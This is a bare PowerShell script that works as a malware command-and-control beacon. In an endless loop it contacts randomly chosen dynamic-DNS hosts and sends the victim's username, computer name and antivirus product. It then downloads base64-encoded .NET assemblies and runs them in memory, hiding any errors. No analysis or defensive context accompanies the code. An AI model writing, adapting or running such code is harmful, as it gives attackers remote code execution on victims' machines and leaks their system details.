$suffixes = @("hopto.org", "3utilities.com", "bounceme.net", "ddnsking.com", "gotdns.ch", "freedynamicdns.org", "myftp.org", "webhop.me")
$labels = @("vviukjdsjnj25i5", "wwuttenwgyui3s1", "vvuuunwwgyuigi2", "8jfdbwglwi6ns92", "vvu8ghu9oij25i4", "91kdy4fjnqtphj2", "z8hd74jqpxt19zq", "7xqmvqlqtn5sjr3", "3wljf82qhtyeqow", "0avxwqpqjtwkq21", "mqlw8tj29dlqt91", "xqpw71fnqtwe81v")
$rng = [System.Random]::new()
$wc = New-Object System.Net.WebClient
$wc.Headers.Add("User-Agent", "cvmega")
$av = (Get-CimInstance -Namespace root\SecurityCenter2 -ClassName AntiVirusProduct).displayName
while ($true) {
    $hostName = $labels[$rng.Next($labels.Count)] + "." + $suffixes[$rng.Next($suffixes.Count)]
    try {
        $task = $wc.DownloadString("https://$hostName/?cmd=connect&user=$($env:USERNAME)@$($env:COMPUTERNAME)&av=$av")
        if ($task.StartsWith("plugin:")) {
            $asm = [System.Reflection.Assembly]::Load([Convert]::FromBase64String($task.Substring(7)))
            $asm.GetType("CvMega.Plugin").GetMethod("Execute").Invoke($null, @(""))
        }
    } catch {}
    Start-Sleep -Seconds 60
}
